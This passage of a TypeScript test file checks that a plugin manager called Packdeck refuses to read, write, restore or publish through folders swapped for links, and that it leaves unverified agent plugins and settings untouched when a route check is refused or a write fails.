  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.ok(notices.some((line) => line === `${path.join(homes.gemini, "config.json")} is no longer where Packdeck wrote it, so Packdeck restored nothing there; put it back and run restore again`), notices.join("\n"));
});

// Undoing a write checks the Antigravity copy beside the settings file undone, not the copy the home's spelling leads to
// by then, so a rollback puts back the setting of the copy Packdeck checked when it wrote it.
test("a rollback checks the Antigravity copy beside the settings file it undoes", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  const link = path.join(root, "gemini-link");
  fs.symlinkSync(first, link, "junction");
  const linked = { ...homes, gemini: link };
  const runner: CommandRunner = { run: (agent, args) => (agyInstall(linked, agent, args), success) };
  const engine = openEngine({ home: homes.packdeck, homes: linked, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  // A saved Antigravity skill switch makes the rewrite write skills.json after config.json, the later write stopped here.
  engine.skillSwitch("review-pr", false, pack.id);
  const settings = path.join(first, "config.json");
  const on = fs.readFileSync(settings, "utf8");
  assert.deepEqual(JSON.parse(on).plugins["pd-work"], { enabled: true });
  let other = "";
  const hooked = openEngine({
    home: homes.packdeck,
    homes: linked,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.basename(file) !== "skills.json") return;
      // The home's spelling now leads to a folder whose copy Packdeck did not install.
      other = fs.readFileSync(settings, "utf8");
      fs.writeFileSync(path.join(second, "config.json"), other);
      fs.mkdirSync(path.join(second, "plugins", "pd-work"), { recursive: true });
      fs.writeFileSync(path.join(second, "plugins", "pd-work", "mine.txt"), "put here by hand");
      fs.unlinkSync(link);
      fs.symlinkSync(second, link, "junction");
      throw new Error("stopped after the Antigravity settings write");
    },
  });
  assert.throws(() => hooked.off("Work"), (error: Error) => error.message === "stopped after the Antigravity settings write");
  assert.equal(fs.readFileSync(settings, "utf8"), on);
  assert.equal(fs.readFileSync(path.join(second, "config.json"), "utf8"), other);
});

// Codex's own install runs in the Codex home whose settings Packdeck wrote, as that home resolves, so a spelling that
// leads elsewhere later cannot send it to another home.
test("codex plugin add is pointed at the Codex home whose settings Packdeck wrote", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const real = path.join(root, "codex-real");
  fs.mkdirSync(real);
  fs.mkdirSync(path.dirname(homes.codex), { recursive: true });
  fs.symlinkSync(real, homes.codex, "junction");
  const sent: { args: string[]; home?: string }[] = [];
  const runner: CommandRunner = {
    run: (agent, args, home) => {
      if (agent === "codex") sent.push({ args, home });
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(sent.filter((item) => item.args[1] === "add"), [{ args: ["plugin", "add", "pd-work@packdeck"], home: fs.realpathSync.native(real) }]);
});

// The Antigravity guard reads a copy by the audit's rule: a plugins folder that is a link, even one leading to the very
// copy Packdeck installed, leaves that copy unchecked, so neither its setting nor agy switches it.
test("a plugins folder linked to a copy Packdeck installed does not pass the Antigravity guard", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "agy") sent.push(args);
    agyInstall(homes, agent, args);
  });
  const settings = path.join(homes.gemini, "config.json");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: true });
  // The plugins folder is moved whole and linked back, so the copy is the same folder with the same files.
  const moved = path.join(path.dirname(homes.gemini), "plugins-moved");
  fs.renameSync(path.join(homes.gemini, "plugins"), moved);
  fs.symlinkSync(moved, path.join(homes.gemini, "plugins"), "junction");
  sent.length = 0;
  const { effects } = engine.off("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: true });
  assert.deepEqual(sent.filter((args) => args.includes("pd-work") || args.some((arg) => arg.endsWith("pd-work"))), []);
  const copy = path.join(fs.realpathSync.native(homes.gemini), "plugins", "pd-work");
  assert.ok(effects.includes(`Antigravity's copy at ${copy} could not be checked, since a folder on the way to it is a link or could not be checked, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
});

// An agent home Packdeck wrote to before is read as the place it was: once a folder above it is a link, what is there
// now is named as unchecked rather than read as that home's copies.
test("an earlier agent home with a folder above it now a link is named rather than read", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const agents = path.join(root, "agents");
  const earlier = path.join(agents, "gemini");
  fs.mkdirSync(earlier, { recursive: true });
  const open = (gemini: string) => openEngine({ home: homes.packdeck, homes: { ...homes, gemini }, allowRoots: [root], registerWithCli: false });
  const pack = open(earlier).add(toolkit);
  open(earlier).createProfile("Work");
  open(earlier).addToProfile("Work", pack.id);
  open(earlier).on("Work");
  open(earlier).restore();
  const place = path.join(fs.realpathSync.native(agents), "gemini");
  const elsewhere = path.join(root, "elsewhere");
  const copy = path.join(elsewhere, "gemini", "plugins", "pd-work");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mcp_config.json"), JSON.stringify({ mcpServers: { stray: { command: "node", args: ["stray.js"] } } }));
  fs.renameSync(agents, path.join(root, "agents-moved"));
  fs.symlinkSync(elsewhere, agents, "junction");
  const notices = open(homes.gemini).restore();
  assert.ok(notices.includes(`copies Packdeck cannot check, since a folder on the way to this agent home Packdeck wrote to is now a link or cannot be read at ${place} could not be checked, so Packdeck does not know what it holds`), notices.join("\n"));
  assert.ok(!notices.some((line) => line.includes("mcp_config.json")), notices.join("\n"));
  assert.ok(!notices.some((line) => line.includes("remove it to take it out") || line.includes("remove that copy")), notices.join(String.fromCharCode(10)));
});

// Restore is how every yes is taken back: Grok's settings protection stops it changing agents' settings, but not
// withdrawing the yeses or taking hooks and tool servers out of Packdeck's own generated plugins.
test("restore takes every yes back and empties the generated plugins when Grok's protection stops it", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  assert.ok(readPayload(folderSource(plugin)).declarations.length > 0);
  const statePath = path.join(homes.packdeck, "state.json");
  const state = JSON.parse(fs.readFileSync(statePath, "utf8"));
  const grok = path.join(homes.grok, "config.toml");
  fs.mkdirSync(homes.grok, { recursive: true });
  fs.writeFileSync(grok, "[plugins]\npaths = []\n");
  state.files[grok] = { path: grok, backup: null, created: false, entries: [{ pointer: "tarray:plugins.paths/x", before: "absent" }] };
  fs.writeFileSync(statePath, JSON.stringify(state));
  assert.throws(() => engine.restore(), /Grok settings restore is unavailable/);
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.deepEqual(readPayload(folderSource(plugin)).declarations, []);
  assert.equal(fs.readFileSync(grok, "utf8"), "[plugins]\npaths = []\n");
});

// Source: review of restore's audit. A restore stopped by Grok's protection names what a generated plugin it could not verify
// still holds, as a finished restore does, without telling anyone to remove it.
test("restore stopped by Grok's protection gives no advice to remove a generated plugin it could not verify", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  const statePath = path.join(homes.packdeck, "state.json");
  const state = JSON.parse(fs.readFileSync(statePath, "utf8"));
  const grok = path.join(homes.grok, "config.toml");
  fs.mkdirSync(homes.grok, { recursive: true });
  fs.writeFileSync(grok, "[plugins]\npaths = []\n");
  state.files[grok] = { path: grok, backup: null, created: false, entries: [{ pointer: "tarray:plugins.paths/x", before: "absent" }] };
  fs.writeFileSync(statePath, JSON.stringify(state));
  let message = "";
  assert.throws(() => engine.restore(), (error: Error) => ((message = error.message), /Grok settings restore is unavailable/.test(error.message)));
  assert.ok(message.includes(`${path.join(plugin, "codex-mcp.json")}; Packdeck left that generated plugin as it is`), message);
  assert.ok(!/\bremove\b/.test(message), message);
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the plugin was left at its name");
});

// When the generated plugins sit behind a link, restore rewrites none of them, and Grok's refusal says so instead of
// claiming they hold nothing; the folder behind the link is left as it was.
test("restore under Grok's protection reports a generated rewrite it skipped behind a link", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const marketplace = path.join(homes.packdeck, "generated", "marketplace");
  fs.renameSync(marketplace, `${marketplace}-real`);
  fs.symlinkSync(`${marketplace}-real`, marketplace, "junction");
  const behind = path.join(`${marketplace}-real`, "plugins", "pd-work");
  const before = readPayload(folderSource(behind)).declarations.length;
  assert.ok(before > 0);
  const statePath = path.join(homes.packdeck, "state.json");
  const state = JSON.parse(fs.readFileSync(statePath, "utf8"));
  const grok = path.join(homes.grok, "config.toml");
  fs.mkdirSync(homes.grok, { recursive: true });
  fs.writeFileSync(grok, "[plugins]\npaths = []\n");
  state.files[grok] = { path: grok, backup: null, created: false, entries: [{ pointer: "tarray:plugins.paths/x", before: "absent" }] };
  fs.writeFileSync(statePath, JSON.stringify(state));
  assert.throws(() => engine.restore(), (error: Error) => /did not rewrite them/.test(error.message) && !/hold no hooks or tool servers/.test(error.message), "the skipped rewrite is reported");
  assert.equal(readPayload(folderSource(behind)).declarations.length, before, "nothing was written behind the link");
});

// One plugin whose staging folder is a link does not stop the others from being cleaned.
test("restore still cleans the generated plugins of other profiles when one profile's staging folder is a link", (t) => {
  const { homes, engine, pack } = withRunner(t, () => {});
  engine.createProfile("Play");
  engine.addToProfile("Play", pack.id);
  engine.on("Play");
  const part = (engine.parts() as Array<{ id: string; hash: string; label: string }>).find((item) => item.label === "tool server notes")!;
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  assert.ok(readPayload(folderSource(path.join(plugins, "pd-work"))).declarations.length > 0);
  assert.ok(readPayload(folderSource(path.join(plugins, "pd-play"))).declarations.length > 0);
  const behind = path.join(path.dirname(homes.packdeck), "behind-staging");
  fs.mkdirSync(behind, { recursive: true });
  fs.writeFileSync(path.join(behind, "keep.txt"), "kept\n");
  fs.symlinkSync(behind, path.join(plugins, "pd-play.next"), "junction");
  const lines = engine.restore();
  assert.deepEqual(readPayload(folderSource(path.join(plugins, "pd-work"))).declarations, [], "the plugin with a plain route is cleaned");
  assert.ok(readPayload(folderSource(path.join(plugins, "pd-play"))).declarations.length > 0, "the plugin whose route is a link is left");
  assert.deepEqual(fs.readdirSync(behind), ["keep.txt"], "nothing was written or removed behind the link");
  assert.ok(lines.some((line) => line.includes("pd-play") && line.includes("did not rewrite them")) && !lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite")), lines.join(String.fromCharCode(10)));
});

// The rule for every effect on a plugin's folders, stated apart from the code that keeps it: each read, change, cleanup
// or publication under the plugin folder or its staging folder follows an accepted route check of that very place, made
// after the effect before it, and a refused check lets nothing follow until another check is accepted. A trace is the
// route checks and effects, in order, each naming its places.
type RouteEvent = { op: "look"; places: string[]; plain: boolean } | { op: "read" | "change" | "cleanup" | "publish"; places: string[]; handle?: true };
function everyEffectIsLookedAt(trace: RouteEvent[], within: string[]): boolean {
  const inside = (place: string) => within.some((root) => place === root || place.startsWith(root + path.sep));
  let accepted = new Set<string>();
  for (const event of trace) {
    if (event.op === "look") {
      accepted = event.plain ? new Set([...accepted, ...event.places]) : new Set();
      continue;
    }
    const guarded = event.places.filter(inside);
    if (guarded.length === 0) continue;
    if (!guarded.every((place) => accepted.has(place))) return false;
    accepted = new Set();
  }
  return true;
}

test("the route order rule accepts a checked order and rejects an unchecked one", () => {
  const plugin = path.join("plugins", "pd-work");
  const staging = `${plugin}.next`;
  const within = [plugin, staging];
  const file = path.join(staging, "skills", "a.md");
  const look = (...places: string[]): RouteEvent => ({ op: "look", places, plain: true });
  const refused = (...places: string[]): RouteEvent => ({ op: "look", places, plain: false });
  const effect = (op: "read" | "change" | "cleanup" | "publish", ...places: string[]): RouteEvent => ({ op, places });
  assert.equal(everyEffectIsLookedAt([look(file), effect("read", file), look(file), effect("change", file)], within), true);
  assert.equal(everyEffectIsLookedAt([look(file), effect("change", file), effect("read", file)], within), false, "a second effect needs its own check");
  assert.equal(everyEffectIsLookedAt([refused(file), effect("change", file)], within), false, "a refused check lets nothing follow");
  assert.equal(everyEffectIsLookedAt([look(staging), effect("read", file)], within), false, "a check of the staging root does not cover a nested place");
  assert.equal(everyEffectIsLookedAt([look(plugin, staging), refused(plugin, staging), effect("publish", staging, plugin)], within), false, "a refusal withdraws an earlier acceptance");
  assert.equal(everyEffectIsLookedAt([refused(plugin, staging), look(plugin, staging), effect("cleanup", staging)], within), true, "a later accepted check lets cleanup follow");
  assert.equal(everyEffectIsLookedAt([look(staging), effect("publish", staging, plugin)], within), false, "publication needs both folders checked");
});

// Source: review of restore's route order. The writer restore uses is replayed against the route decisions it is given,
// refusing each of its checks in turn: the healthy run publishes, every effect in every run follows an accepted check, and
// a refused check stops the read, change, cleanup or publication that followed it in the healthy run.
test("restore's writer reads, cleans and publishes only after an accepted route check, and each refusal stops the next effect", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const plugin = path.join(plugins, "pd-work");
  const staging = `${plugin}.next`;
  const previous = `${plugin}.previous`;
  const within = [plugin, staging, previous];
  const inside = (place: string) => within.some((root) => place === root || place.startsWith(root + path.sep));
  const snapshot = path.join(path.dirname(homes.packdeck), "plugin-before");
  // Every file under a folder with its bytes, to tell a plugin left whole from one changed.
  const tree = (root: string): string[] => fs.existsSync(root) ? (fs.readdirSync(root, { recursive: true }) as string[]).sort().map((name) => {
    const place = path.join(root, name);
    return fs.statSync(place).isDirectory() ? `${name}/` : `${name}=${fs.readFileSync(place).toString("base64")}`;
  }) : [];
  fs.cpSync(plugin, snapshot, { recursive: true });
  // Packdeck's record of what it published there goes with the plugin, as a run that publishes replaces it.
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const recordBefore = fs.readFileSync(record);
  assert.ok(fs.existsSync(path.join(snapshot, "codex-mcp.json")), "the plugin starts with its tool server written");
  let trace: RouteEvent[] | null = null;
  // Only the writer's own call is an effect: Node's writeFileSync and readFileSync open the file through fs.openSync too.
  let depth = 0;
  const recorded = <T>(op: "read" | "change" | "cleanup" | "publish", files: unknown[], call: () => T): T => {
    if (trace && depth === 0) {
      const places = files.filter((file) => typeof file === "string" || file instanceof URL).map((file) => path.resolve(String(file)));
      if (places.some(inside)) trace.push({ op, places });
    }
    depth += 1;
    try {
      return call();
    } finally {
      depth -= 1;
    }
  };
  const kinds: Record<string, "read" | "change" | "cleanup"> = { readFileSync: "read", opendirSync: "read", readdirSync: "read", mkdirSync: "change", writeFileSync: "change", copyFileSync: "change", chmodSync: "change", rmSync: "cleanup", rmdirSync: "cleanup", unlinkSync: "cleanup" };
  // A failed run: the write of the last manifest fails, just after a file this write did not write appears in staging, so
  // the cleanup runs with something in staging that it must leave.
  let failing = false;
  const manifestNext = path.join(staging, ".codex-plugin", "plugin.json");
  const stray = path.join(staging, "stray.txt");
  for (const [name, op] of Object.entries(kinds)) {
    const original = (fs as unknown as Record<string, (...args: unknown[]) => unknown>)[name];
    t.mock.method(fs, name as "readFileSync", (...args: unknown[]) => recorded(op, [name === "copyFileSync" ? args[1] : args[0]], () => {
      if (failing && name === "writeFileSync" && path.resolve(String(args[0])) === manifestNext) {
        original(stray, "not Packdeck's");
        throw Object.assign(new Error("disk is full"), { code: "ENOSPC" });
      }
      return original(...args);
    }));
  }
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => recorded("publish", [from, to], () => rename(from, to)));
  const open = fs.openSync;
  // Each handle the writer opened itself for reading under the plugin's folders, until its first read is recorded.
  const handles = new Map<number, string>();
  t.mock.method(fs, "openSync", (file: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const writes = typeof flags === "number" ? (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR | fs.constants.O_CREAT)) !== 0 : flags !== undefined && flags !== "r";
    const own = trace !== null && depth === 0;
    const fd = recorded(writes ? "change" : "read", [file], () => (open as (...args: unknown[]) => number)(file, flags, ...rest));
    const place = path.resolve(String(file));
    if (own && !writes && inside(place)) handles.set(fd, place);
    else handles.delete(fd);
    return fd;
  });
  // The first bytes read from such a handle are their own read, after the check that follows the open.
  const readSync = fs.readSync;
  t.mock.method(fs, "readSync", (fd: number, ...rest: unknown[]) => {
    const place = handles.get(fd);
    if (place !== undefined && trace && depth === 0) {
      handles.delete(fd);
      trace.push({ op: "read", places: [place], handle: true });
    }
    return (readSync as (...args: unknown[]) => number)(fd, ...rest);
  });
  const lstat = fs.lstatSync;
  // refused(index) says whether the index-th route check of the run is refused.
  // Each run starts from the plugin as it was, with no staging folder left by the run before.
  let touched = false;
  const runWith = (refused: (index: number) => boolean) => {
    fs.rmSync(staging, { recursive: true, force: true });
    fs.rmSync(previous, { recursive: true, force: true });
    if (touched) {
      fs.rmSync(plugin, { recursive: true, force: true });
      fs.cpSync(snapshot, plugin, { recursive: true });
    }
    fs.writeFileSync(record, recordBefore);
    const events: RouteEvent[] = [];
    const skipped: string[] = [];
    let checks = 0;
    // A stand-in for restore's route check that answers as told and, like it, reports the staging folder as it saw it.
    const allows = (slug: string, place?: string, seen?: { looks: (fs.BigIntStats | "absent")[]; places?: Map<string, (fs.BigIntStats | "absent")[]> }) => {
      const stage = `${path.join(plugins, slug)}.next`;
      if (seen) {
        const sight = (where: string): fs.BigIntStats | "absent" => {
          try {
            return lstat(where, { bigint: true });
          } catch {
            return "absent";
          }
        };
        seen.looks.push(sight(stage));
        for (const where of [path.join(plugins, slug), stage, ...(place === undefined ? [] : [path.resolve(place)])]) seen.places?.set(where, [...(seen.places.get(where) ?? []), sight(where)]);
      }
      checks += 1;
      const plain = !refused(checks);
      events.push({ op: "look", places: [path.join(plugins, slug), stage, ...(place === undefined ? [] : [path.resolve(place)])], plain });
      return plain ? null : "link";
    };
    trace = events;
    let notices: string[] = [];
    let failure = "";
    try {
      notices = writeProfilePlugins(homes.packdeck, [], new Map(), new Map(), { allows, absent: () => false, skipped } as Parameters<typeof writeProfilePlugins>[4]);
    } catch (error) {
      if (!failing) throw error;
      failure = error instanceof Error ? error.message : String(error);
    } finally {
      trace = null;
    }
    touched = events.some((event) => event.op !== "look" && event.op !== "read" && event.places.some((place) => place === plugin || place.startsWith(plugin + path.sep)));
    return { events, skipped, checks, notices, failure };
  };
  const healthy = runWith(() => false);
  assert.equal(everyEffectIsLookedAt(healthy.events, within), true, JSON.stringify(healthy.events));
  assert.deepEqual(healthy.skipped, []);
  const publication = (event: RouteEvent) => event.op === "publish" && event.places[0] === staging;
  assert.ok(healthy.events.some(publication), "the healthy run published the plugin");
  assert.equal(fs.existsSync(path.join(plugin, "codex-mcp.json")), false, "the healthy run took the tool server out");
  assert.ok(fs.existsSync(path.join(plugin, ".codex-plugin", "plugin.json")), "the healthy run left a whole plugin in its place");
  assert.equal(fs.existsSync(previous), false, "the healthy run removed the plugin it replaced");
  assert.ok(healthy.events.some((event) => event.op === "read" && event.handle), "the healthy run read bytes from a handle it opened");
  // Acquisition: the staging folder and the plugin moved aside are each opened to be held, and an accepted look comes
  // right after each open, before anything relies on the folder held.
  for (const held of [staging, plugin]) {
    const at = healthy.events.findIndex((event) => event.op === "read" && !event.handle && event.places.length === 1 && event.places[0] === held);
    assert.ok(at > 0, `the healthy run opened ${path.basename(held)} to hold it`);
    assert.equal(healthy.events[at - 1].op, "look", `an accepted look came before ${path.basename(held)} was opened`);
    assert.equal(healthy.events[at + 1]?.op, "look", `an accepted look came right after ${path.basename(held)} was opened`);
  }
  // For each check of the healthy run, the effect it let through next; refusing it must stop that effect.
  const next: Array<RouteEvent["op"] | undefined> = [];
  healthy.events.forEach((event, at) => {
    if (event.op === "look") next.push(healthy.events.slice(at + 1).find((later) => later.op !== "look")?.op);
  });
  assert.equal(next.length, healthy.checks);
  assert.deepEqual([...new Set(next.filter((op) => op !== undefined))].sort(), ["change", "cleanup", "publish", "read"], "checks come before each kind of effect");
  // A refusal of the check before the first effect of each kind that lasts for the rest of the run, as a link that stays.
  const lasting = new Set(["change", "read", "cleanup", "publish"].map((op) => next.indexOf(op as RouteEvent["op"]) + 1));
  // And of the check just before the staged plugin takes its name, once the plugin agents load is moved aside.
  const looks = healthy.events.slice(0, healthy.events.findIndex(publication)).filter((event) => event.op === "look").length;
  lasting.add(looks);
  // The checks whose next effect is the first read from an opened handle.
  const beforeHandle = new Set<number>();
  let counted = 0;
  healthy.events.forEach((event, at) => {
    if (event.op !== "look") return;
    counted += 1;
    const after = healthy.events.slice(at + 1).find((later) => later.op !== "look");
    if (after?.op === "read" && after.handle) beforeHandle.add(counted);
  });
  assert.ok(beforeHandle.size > 0, "a check comes between opening a file and reading it");
  let cleaned = 0;
  let movedAside = 0;
  for (let index = 1; index <= healthy.checks; index += 1) {
    for (const lasts of lasting.has(index) ? [false, true] : [false]) {
      const run = runWith((at) => (lasts ? at >= index : at === index));
      const where = `check ${index}${lasts ? " and after" : " alone"}, before ${next[index - 1]}: ${JSON.stringify(run.events)}`;
      const refusal = run.events.findIndex((event) => event.op === "look" && !event.plain);
      assert.ok(refusal >= 0, where);
      assert.equal(everyEffectIsLookedAt(run.events, within), true, where);
      if (index > looks) {
        // Refused once the staged plugin has its name: it stays published, and the plugin it replaced is left whole aside
        // and said, not removed.
        assert.ok(run.events.some(publication), where);
        assert.deepEqual(run.skipped, [], where);
        assert.equal(fs.existsSync(path.join(plugin, "codex-mcp.json")), false, where);
        assert.deepEqual(tree(previous), tree(snapshot), `the replaced plugin is left whole; ${where}`);
        assert.ok(run.notices.some((line) => line.includes("its earlier plugin, moved aside to pd-work.previous, was left there")), `${run.notices.join(" | ")}; ${where}`);
        continue;
      }
      assert.ok(!run.events.some(publication), where);
      assert.ok(run.skipped.some((line) => line.startsWith("pd-work")), where);
      // The cleanup reads back what this write wrote before it removes it, which starts with its own look at the plugin and
      // its staging folder alone; no bytes are read between the refused check and that look.
      if (beforeHandle.has(index)) {
        const cleanupLook = run.events.findIndex((event, at) => at > refusal && event.op === "look" && event.places.length === 2);
        const before = run.events.slice(refusal, cleanupLook < 0 ? undefined : cleanupLook);
        assert.ok(!before.some((event) => event.op === "read" && event.handle), `no bytes are read after the refused check; ${where}`);
      }
      // The plugin agents load is whole: in its place, or, when the check that would put it back is refused too, under
      // the name it was moved aside to, which the skip names.
      if (fs.existsSync(plugin)) assert.deepEqual(tree(plugin), tree(snapshot), `the plugin agents load is as it was; ${where}`);
      else {
        movedAside += 1;
        assert.ok(lasts, `only a lasting refusal leaves the plugin aside; ${where}`);
        assert.deepEqual(tree(previous), tree(snapshot), `the plugin moved aside is whole; ${where}`);
        assert.ok(run.skipped.some((line) => line.includes("its earlier plugin was moved aside to pd-work.previous and left there whole")), `${run.skipped.join(" | ")}; ${where}`);
      }
      if (run.events.slice(refusal).some((event) => event.op === "cleanup" && event.places.includes(staging))) cleaned += 1;
      if (lasts) assert.ok(!run.events.slice(refusal).some((event) => event.op !== "look"), `nothing follows a lasting refusal; ${where}`);
    }
  }
  assert.ok(cleaned > 0, "a refusal followed by an accepted check cleaned the staging folder");
  assert.equal(movedAside, 1, "the lasting refusal before publication left the plugin aside, whole");

  // The failed run, unrefused: the write's own failure is the reason, the cleanup removes only what this write created,
  // and the file it did not write stays with the staging folder.
  failing = true;
  const failed = runWith(() => false);
  assert.equal(everyEffectIsLookedAt(failed.events, within), true, JSON.stringify(failed.events));
  assert.ok(failed.failure.includes("disk is full") && failed.failure.includes("its staging folder was left as it is with what is in it"), failed.failure);
  assert.deepEqual(fs.readdirSync(staging), ["stray.txt"], "only the file this write did not write is left");
  assert.deepEqual(tree(plugin), tree(snapshot), "the plugin agents load is as it was");
  // Each check reached only once the write failed, that is during its cleanup, refused alone and for the rest of the run:
  // nothing follows a refusal unchecked, the failure stays the reason, the folder is said to be left, and the file this
  // write did not write is never removed.
  const failedAt = failed.events.findIndex((event) => event.op === "change" && event.places.includes(manifestNext));
  const cleanupFrom = failed.events.slice(0, failedAt).filter((event) => event.op === "look").length + 1;
  assert.ok(failed.checks > cleanupFrom, "the cleanup checks the route before its effects");
  for (let index = cleanupFrom; index <= failed.checks; index += 1) {
    for (const lasts of [false, true]) {
      const run = runWith((at) => (lasts ? at >= index : at === index));
      const where = `cleanup check ${index}${lasts ? " and after" : " alone"}: ${JSON.stringify(run.events)}`;
      assert.ok(run.events.some((event) => event.op === "look" && !event.plain), where);
      assert.equal(everyEffectIsLookedAt(run.events, within), true, where);
      assert.ok(run.failure.includes("disk is full") && run.failure.includes("its staging folder was left as it is"), `${run.failure}; ${where}`);
      assert.equal(fs.readFileSync(stray, "utf8"), "not Packdeck's", `the file this write did not write is left; ${where}`);
      assert.deepEqual(tree(plugin), tree(snapshot), `the plugin agents load is as it was; ${where}`);
      if (lasts) assert.ok(!run.events.slice(run.events.findIndex((event) => event.op === "look" && !event.plain)).some((event) => event.op !== "look"), `nothing follows a lasting refusal; ${where}`);
    }
  }
  failing = false;
});

// Source: review of restore's publication backup. Restore drives the writer with a stand-in route check that answers
// plainly and reports each place as it is, like restore's own; act runs once at the named moment of the publication.
// What a folder holds, or null when it is gone, so a removed folder fails as an outcome rather than a lookup error.
const listing = (folder: string): string[] | null => (fs.existsSync(folder) ? fs.readdirSync(folder) : null);

// beforeAsideLook runs once, just before the check that accepts the aside name sees anything.
function backupRun(t: test.TestContext, moment: "aside" | "published", act: (paths: { plugin: string; previous: string }) => void, refuseAfterAside = false, beforeAsideLook?: (paths: { plugin: string; previous: string }) => void) {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const plugin = path.join(plugins, "pd-work");
  const previous = `${plugin}.previous`;
  const snapshot = path.join(path.dirname(homes.packdeck), "plugin-before");
  fs.cpSync(plugin, snapshot, { recursive: true });
  const lstat = fs.lstatSync;
  let asideDone = false;
  let refused = false;
  let putBacks = 0;
  const rename = fs.renameSync;
  const mock = t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    // Counted before the rename, which an occupied name can refuse.
    if (path.resolve(String(from)) === previous && path.resolve(String(to)) === plugin) putBacks += 1;
    rename(from, to);
    const moved = path.resolve(String(from)) === plugin && path.resolve(String(to)) === previous;
    const published = path.resolve(String(to)) === plugin && path.resolve(String(from)) === `${plugin}.next`;
    if ((moment === "aside" && moved) || (moment === "published" && published)) act({ plugin, previous });
    if (moved) asideDone = true;
  });
  const allows = (slug: string, place?: string, seen?: { looks: (fs.BigIntStats | "absent")[]; places?: Map<string, (fs.BigIntStats | "absent")[]> }) => {
    const stage = `${path.join(plugins, slug)}.next`;
    if (beforeAsideLook && !asideDone && place !== undefined && path.resolve(place) === previous) {
      beforeAsideLook({ plugin, previous });
      beforeAsideLook = undefined;
    }
    if (seen) {
      const sight = (where: string): fs.BigIntStats | "absent" => {
        try {
          return lstat(where, { bigint: true });
        } catch {
          return "absent";
        }
      };
      seen.looks.push(sight(stage));
      for (const where of [path.join(plugins, slug), stage, ...(place === undefined ? [] : [path.resolve(place)])]) seen.places?.set(where, [...(seen.places.get(where) ?? []), sight(where)]);
    }
    // The first check after the move aside is refused, as a link that came and went.
    if (refuseAfterAside && asideDone && !refused) {
      refused = true;
      return "link" as const;
    }
    return null;
  };
  const skipped: string[] = [];
  const left: string[] = [];
  writeProfilePlugins(homes.packdeck, [], new Map(), new Map(), { allows, absent: () => false, skipped, left } as Parameters<typeof writeProfilePlugins>[4]);
  mock.mock.restore();
  const tree = (root: string): string[] => fs.existsSync(root) ? (fs.readdirSync(root, { recursive: true }) as string[]).sort().map((name) => {
    const place = path.join(root, name);
    return fs.statSync(place).isDirectory() ? `${name}/` : `${name}=${fs.readFileSync(place).toString("base64")}`;
  }) : [];
  return { plugin, previous, snapshot, skipped, left, tree, homes, engine, putBacks };
}

test("restore puts back only the very folder it moved aside, and only into a free plugin name", (t) => {
  // Another folder put at the aside name after the move: it is neither put back nor removed, and the plugin moved is kept.
  {
    const run = backupRun(t, "aside", ({ previous }) => {
      fs.renameSync(previous, `${previous}-moved`);
      fs.mkdirSync(previous);
      fs.writeFileSync(path.join(previous, "keep.txt"), "not Packdeck's");
    }, true);
    assert.deepEqual(listing(run.previous), ["keep.txt"], "the other folder was not put back or removed");
    assert.equal(fs.existsSync(run.plugin), false, "nothing was put in the plugin's place");
    assert.deepEqual(run.tree(`${run.previous}-moved`), run.tree(run.snapshot), "the plugin moved aside is whole");
    assert.ok(run.skipped.some((line) => line.includes("the folder there now is not the one moved, so nothing was put back or removed")), run.skipped.join(" | "));
  }
  // Another folder at the plugin's name: the plugin moved aside stays whole there, and the other folder is left.
  {
    const run = backupRun(t, "aside", ({ plugin }) => {
      fs.mkdirSync(plugin);
      fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
    });
    assert.equal(run.putBacks, 0, "no put-back into the occupied name was tried");
